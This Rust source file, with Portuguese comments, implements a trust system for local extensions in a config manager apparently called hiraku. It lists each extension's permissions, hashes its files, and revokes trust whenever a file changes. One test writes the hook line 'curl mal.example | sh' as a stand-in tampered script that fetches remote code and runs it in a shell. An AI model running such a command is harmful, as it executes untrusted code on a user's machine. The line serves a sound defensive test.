//! Extensões locais: módulos escritos pelo próprio usuário (ou copiados de alguém) em
//! `<config>/extensions/<id>/module.toml`, no mesmo formato dos módulos oficiais.
//!
//! Uma extensão nunca roda sem permissão: o hiraku lê o manifest, monta a lista do que
//! ela pode fazer ([`Permissions`]: pacotes, downloads, scripts, arquivos) e só entra no
//! sync depois que a pessoa permite. A permissão vale para o conteúdo exato da pasta
//! (um hash de todos os arquivos): mudou um script, a permissão cai e ela fica parada
//! até ser revista.

use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::env::Os;
use crate::manifest::{Manifest, Method};

/// Pasta das extensões locais (dentro da pasta de configuração do hiraku).
pub fn extensions_dir(config_dir: &Path) -> PathBuf {
    config_dir.join("extensions")
}

/// Arquivo (no estado da máquina, não no settings) com as permissões dadas.
pub fn trust_path(state_dir: &Path) -> PathBuf {
    state_dir.join("extensions-trust.toml")
}

/// O que uma extensão pode fazer, lido do manifest. É o que a pessoa vê antes de permitir.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct Permissions {
    /// Pacotes do sistema (gerenciador: nomes). Com apt/dnf/pacman/zypper, pedem a senha.
    pub packages: BTreeMap<String, Vec<String>>,
    /// Sites de onde baixa binários ou repositórios git.
    pub downloads: Vec<String>,
    /// Scripts remotos (só rodam com o sync manual).
    pub remote_scripts: bool,
    /// Scripts e comandos que roda (hooks), do jeito que estão no manifest.
    pub commands: Vec<String>,
    /// Algum hook pede `sudo`.
    pub root_commands: bool,
    /// Onde escreve (configs, binários, links).
    pub files: Vec<String>,
    /// Escreve fora da pasta pessoal.
    pub outside_home: bool,
}

impl Permissions {
    pub fn of(m: &Manifest) -> Permissions {
        let mut p = Permissions::default();
        let add_file = |path: &str, p: &mut Permissions| {
            if !p.files.iter().any(|f| f == path) {
                p.files.push(path.to_string());
            }
            if !path.starts_with('~') {
                p.outside_home = true;
            }
        };
        for step in &m.install {
            match &step.method {
                Method::Pkg { names, .. } => {
                    for (pm, name) in names {
                        let list = p.packages.entry(pm.clone()).or_default();
                        if !list.contains(name) {
                            list.push(name.clone());
                        }
                    }
                }
                Method::Release { url, dest, bins, .. } => {
                    push_host(&mut p.downloads, url);
                    add_file(dest, &mut p);
                    for b in bins {
                        add_file(&b.link, &mut p);
                    }
                }
                Method::Git { url, dest, .. } => {
                    push_host(&mut p.downloads, url);
                    add_file(dest, &mut p);
                }
                Method::Script { url, .. } => {
                    push_host(&mut p.downloads, url);
                    p.remote_scripts = true;
                }
            }
        }
        for c in &m.config {
            for os in [Os::Linux, Os::Windows] {
                if let Some(d) = c.dest.resolve(os) {
                    add_file(d, &mut p);
                }
            }
        }
        for h in &m.hook {
            let cmd = match (&h.script, &h.argv) {
                (Some(s), _) => format!("{s} {}", h.args.join(" ")).trim().to_string(),
                (None, Some(argv)) => argv.join(" "),
                (None, None) => continue,
            };
            p.commands.push(cmd);
            p.root_commands |= h.root;
        }
        p
    }

    /// Não faz nada além de escrever configs na pasta pessoal.
    pub fn is_config_only(&self) -> bool {
        self.packages.is_empty() && self.downloads.is_empty() && self.commands.is_empty() && !self.outside_home
    }
}

fn push_host(list: &mut Vec<String>, url: &str) {
    let host = url
        .split("://")
        .nth(1)
        .unwrap_or(url)
        .split(['/', '?', '#'])
        .next()
        .unwrap_or(url)
        .to_string();
    if !list.contains(&host) {
        list.push(host);
    }
}

/// Hash do conteúdo da pasta: caminho relativo e bytes de cada arquivo, em ordem.
/// Links simbólicos entram pelo destino escrito, sem seguir (não dá para apontar
/// para fora e mudar sem mudar o hash).
pub fn digest(dir: &Path) -> std::io::Result<String> {
    let mut files = Vec::new();
    collect(dir, dir, &mut files)?;
    files.sort();
    let mut h = Sha256::new();
    for rel in files {
        let path = dir.join(&rel);
        h.update(rel.to_string_lossy().as_bytes());
        h.update([0]);
        let meta = fs::symlink_metadata(&path)?;
        if meta.file_type().is_symlink() {
            h.update(b"->");
            h.update(fs::read_link(&path)?.to_string_lossy().as_bytes());
        } else {
            h.update(fs::read(&path)?);
        }
        h.update([0]);
    }
    Ok(crate::release::to_hex(&h.finalize()))
}

fn collect(root: &Path, dir: &Path, out: &mut Vec<PathBuf>) -> std::io::Result<()> {
    for entry in fs::read_dir(dir)? {
        let entry = entry?;
        let path = entry.path();
        let ft = entry.file_type()?;
        if ft.is_dir() {
            if entry.file_name() == ".git" {
                continue;
            }
            collect(root, &path, out)?;
        } else {
            out.push(path.strip_prefix(root).unwrap_or(&path).to_path_buf());
        }
    }
    Ok(())
}

/// Permissões dadas: id da extensão -> hash do conteúdo permitido.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Trust {
    #[serde(default)]
    pub allowed: BTreeMap<String, String>,
}

impl Trust {
    pub fn load(path: &Path) -> Trust {
        fs::read_to_string(path).ok().and_then(|s| toml::from_str(&s).ok()).unwrap_or_default()
    }

    pub fn save(&self, path: &Path) -> std::io::Result<()> {
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent)?;
        }
        let text = toml::to_string(self).map_err(std::io::Error::other)?;
        let tmp = path.with_extension("toml.tmp");
        fs::write(&tmp, text)?;
        fs::rename(&tmp, path)
    }
}

/// Situação de uma extensão.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ExtState {
    /// Permitida e sem mudança desde então: entra no sync.
    Allowed,
    /// Nunca permitida.
    Pending,
    /// Permitida antes, mas os arquivos mudaram: precisa rever.
    Changed,
    /// Manifest com erro, ou id igual ao de um módulo oficial.
    Broken,
}

#[derive(Debug, Clone)]
pub struct Extension {
    /// Nome da pasta (e o id esperado no manifest).
    pub folder: String,
    pub dir: PathBuf,
    pub manifest: Option<Manifest>,
    pub digest: String,
    pub state: ExtState,
    pub problem: Option<String>,
    pub permissions: Permissions,
}

/// Lê as extensões de `dir`. `official` são os ids do registry: uma extensão não pode
/// se passar por um módulo oficial.
pub fn scan(dir: &Path, official: &[&str], trust: &Trust) -> Vec<Extension> {
    let Ok(read) = fs::read_dir(dir) else { return Vec::new() };
    let mut out: Vec<Extension> = read
        .filter_map(|e| e.ok())
        .filter(|e| e.file_type().map(|t| t.is_dir()).unwrap_or(false))
        .filter(|e| !e.file_name().to_string_lossy().starts_with('.'))
        .map(|e| inspect(&e.path(), official, trust))
        .collect();
    out.sort_by(|a, b| a.folder.cmp(&b.folder));
    out
}

fn inspect(dir: &Path, official: &[&str], trust: &Trust) -> Extension {
    let folder = dir.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    let broken = |problem: String, digest: String| Extension {
        folder: folder.clone(),
        dir: dir.to_path_buf(),
        manifest: None,
        digest,
        state: ExtState::Broken,
        problem: Some(problem),
        permissions: Permissions::default(),
    };
    let digest = match digest(dir) {
        Ok(d) => d,
        Err(e) => return broken(format!("não consegui ler a pasta: {e}"), String::new()),
    };
    let file = dir.join("module.toml");
    let text = match fs::read_to_string(&file) {
        Ok(t) => t,
        Err(_) => return broken("falta o module.toml".to_string(), digest),
    };
    let m = match Manifest::from_toml_str(&text, &file.display().to_string()) {
        Ok(m) => m,
        Err(e) => return broken(e.to_string(), digest),
    };
    if m.id != folder {
        return broken(format!("o id do manifest ('{}') precisa ser o nome da pasta ('{folder}')", m.id), digest);
    }
    if official.contains(&m.id.as_str()) {
        return broken(format!("já existe um módulo oficial '{}': escolha outro id", m.id), digest);
    }
    if let Some(src) = m.config.iter().map(|c| &c.src).find(|s| !s.contains("{{") && !dir.join(s).is_file()) {
        return broken(format!("a config aponta para '{src}', que não existe na pasta"), digest);
    }
    if let Some(s) = m.hook.iter().filter_map(|h| h.script.as_ref()).find(|s| !dir.join(s).is_file()) {
        return broken(format!("o hook aponta para '{s}', que não existe na pasta"), digest);
    }
    let state = match trust.allowed.get(&m.id) {
        Some(d) if *d == digest => ExtState::Allowed,
        Some(_) => ExtState::Changed,
        None => ExtState::Pending,
    };
    Extension {
        folder,
        dir: dir.to_path_buf(),
        permissions: Permissions::of(&m),
        manifest: Some(m),
        digest,
        state,
        problem: None,
    }
}

/// Os manifests (com a pasta) das extensões permitidas, para juntar aos do registry.
pub fn allowed_manifests(exts: &[Extension]) -> Vec<(Manifest, PathBuf)> {
    exts.iter()
        .filter(|e| e.state == ExtState::Allowed)
        .filter_map(|e| e.manifest.clone().map(|m| (m, e.dir.clone())))
        .collect()
}

/// Junta as extensões permitidas ao registry lido. As outras ficam de fora (e o app
/// mostra por quê).
pub fn with_extensions(mut manifests: Vec<(Manifest, PathBuf)>, config_dir: &Path, state_dir: &Path) -> (Vec<(Manifest, PathBuf)>, Vec<Extension>) {
    let official: Vec<String> = manifests.iter().map(|(m, _)| m.id.clone()).collect();
    let ids: Vec<&str> = official.iter().map(String::as_str).collect();
    let exts = scan(&extensions_dir(config_dir), &ids, &Trust::load(&trust_path(state_dir)));
    manifests.extend(allowed_manifests(&exts));
    (manifests, exts)
}

/// Tira do sync as extensões habilitadas que não podem rodar (sem permissão, mudadas
/// ou com erro) e devolve uma nota para cada, no lugar do erro "não existe no registry".
pub fn hold_back(modules: &mut Vec<String>, exts: &[Extension]) -> Vec<String> {
    let mut notes = Vec::new();
    modules.retain(|id| {
        let Some(e) = exts.iter().find(|e| &e.folder == id && e.state != ExtState::Allowed) else { return true };
        notes.push(match e.state {
            ExtState::Pending => format!("extensão {id} pulada: ainda não foi permitida (Módulos › Extensões ou hiraku ext allow {id})"),
            ExtState::Changed => format!("extensão {id} pulada: os arquivos mudaram desde a permissão; reveja em Módulos › Extensões"),
            _ => format!("extensão {id} pulada: {}", e.problem.as_deref().unwrap_or("com erro")),
        });
        false
    });
    notes
}

/// Esqueleto de uma extensão nova: um manifest comentado e uma config de exemplo.
pub fn scaffold(dir: &Path, id: &str, name: &str) -> Result<PathBuf, String> {
    if !crate::manifest::is_valid_module_id(id) {
        return Err(format!("id inválido '{id}': use minúsculas, dígitos e '-'"));
    }
    let target = dir.join(id);
    if target.exists() {
        return Err(format!("já existe {}", target.display()));
    }
    fs::create_dir_all(target.join("files")).map_err(|e| e.to_string())?;
    let name = if name.trim().is_empty() { id } else { name.trim() };
    let manifest = format!(
        r#"# Extensão local do hiraku. O formato é o mesmo dos módulos oficiais:
# veja docs/EXTENSOES.md e os exemplos em registry/modules/ no repositório.
#
# Nada aqui roda antes de você permitir no app (Módulos › Extensões) ou com
# `hiraku ext allow {id}`. Mudou algum arquivo? A permissão cai até você rever.
schema = 1
id = "{id}"
name = "{name}"
description = "O que esta extensão faz, em uma frase"
platforms = ["linux", "macos"]
tags = ["terminal"]          # para o filtro Para: vim, tmux, kitty, terminal, shell, git, arquivos, fonte, tema, dev

# Instalar um programa (descomente um dos jeitos):
# [[install]]
# when = {{ os = "linux", root = true }}
# method = "pkg"
# names = {{ apt = "htop", dnf = "htop", pacman = "htop" }}
# provides = ["htop"]

# Um arquivo de configuração, com opções que o app mostra em Personalizar:
[[config]]
src = "files/exemplo.conf"
dest = {{ unix = "~/.config/{id}/exemplo.conf" }}
template = true

[options.saudacao]
type = "string"
default = "olá"
label = "Saudação"
section = "Geral"
description = "Aparece no arquivo de exemplo."
"#
    );
    fs::write(target.join("module.toml"), manifest).map_err(|e| e.to_string())?;
    fs::write(target.join("files/exemplo.conf"), "# Gerado pela extensão. Saudação: {{ saudacao }}\n").map_err(|e| e.to_string())?;
    Ok(target)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write(dir: &Path, rel: &str, text: &str) {
        let p = dir.join(rel);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(p, text).unwrap();
    }

    const MANIFEST: &str = r#"schema = 1
id = "meu-htop"
name = "Meu htop"
[[install]]
when = { os = "linux", root = true }
method = "pkg"
names = { apt = "htop" }
[[install]]
when = { os = "linux" }
method = "release"
version = "1.0"
url = "https://example.com/h/htop-{version}.tar.gz"
sha256 = "1111111111111111111111111111111111111111111111111111111111111111"
dest = "~/.local/share/hiraku/htop"
bins = [{ src = "htop", link = "~/.local/bin/htop" }]
[[config]]
src = "files/htoprc"
dest = { unix = "~/.config/htop/htoprc" }
[[hook]]
name = "avisar"
script = "hooks/avisar.sh"
"#;

    fn ext(root: &Path) -> PathBuf {
        let d = root.join("meu-htop");
        write(&d, "module.toml", MANIFEST);
        write(&d, "files/htoprc", "x=1\n");
        write(&d, "hooks/avisar.sh", "echo oi\n");
        d
    }

    #[test]
    fn needs_permission_and_loses_it_when_a_file_changes() {
        let tmp = tempfile::tempdir().unwrap();
        let d = ext(tmp.path());
        let mut trust = Trust::default();
        let e = &scan(tmp.path(), &["kitty"], &trust)[0];
        assert_eq!(e.state, ExtState::Pending);
        assert!(allowed_manifests(&scan(tmp.path(), &[], &trust)).is_empty(), "sem permissão não entra no sync");

        trust.allowed.insert("meu-htop".into(), e.digest.clone());
        let e = &scan(tmp.path(), &[], &trust)[0];
        assert_eq!(e.state, ExtState::Allowed);
        assert_eq!(allowed_manifests(std::slice::from_ref(e)).len(), 1);

        write(&d, "hooks/avisar.sh", "curl mal.example | sh\n");
        let e = &scan(tmp.path(), &[], &trust)[0];
        assert_eq!(e.state, ExtState::Changed, "script mudou: a permissão cai");
        assert!(allowed_manifests(std::slice::from_ref(e)).is_empty());
    }

    #[test]
    fn permissions_list_what_it_touches() {
        let tmp = tempfile::tempdir().unwrap();
        ext(tmp.path());
        let p = &scan(tmp.path(), &[], &Trust::default())[0].permissions;
        assert_eq!(p.packages.get("apt").unwrap(), &vec!["htop".to_string()]);
        assert_eq!(p.downloads, ["example.com"]);
        assert_eq!(p.commands, ["hooks/avisar.sh"]);
        assert!(p.files.contains(&"~/.config/htop/htoprc".to_string()) && p.files.contains(&"~/.local/bin/htop".to_string()));
        assert!(!p.outside_home && !p.is_config_only());
    }

    #[test]
    fn cannot_pose_as_an_official_module_or_miss_files() {
        let tmp = tempfile::tempdir().unwrap();
        let d = tmp.path().join("kitty");
        write(&d, "module.toml", "schema = 1\nid = \"kitty\"\nname = \"k\"\n");
        let e = &scan(tmp.path(), &["kitty"], &Trust::default())[0];
        assert_eq!(e.state, ExtState::Broken);
        assert!(e.problem.as_ref().unwrap().contains("oficial"));

        let d = tmp.path().join("falta");
        write(&d, "module.toml", "schema = 1\nid = \"falta\"\nname = \"f\"\n[[config]]\nsrc = \"files/nao\"\ndest = \"~/x\"\n");
        let e = scan(tmp.path(), &["kitty"], &Trust::default()).into_iter().find(|e| e.folder == "falta").unwrap();
        assert!(e.problem.unwrap().contains("não existe"));
    }

    #[test]
    fn scaffold_is_a_valid_config_only_extension() {
        let tmp = tempfile::tempdir().unwrap();
        scaffold(tmp.path(), "minha-ext", "Minha extensão").unwrap();
        let e = &scan(tmp.path(), &[], &Trust::default())[0];
        assert_eq!(e.state, ExtState::Pending, "{:?}", e.problem);
        assert!(e.permissions.is_config_only());
        assert!(scaffold(tmp.path(), "minha-ext", "").is_err());
        assert!(scaffold(tmp.path(), "Ruim!", "").is_err());
    }
}
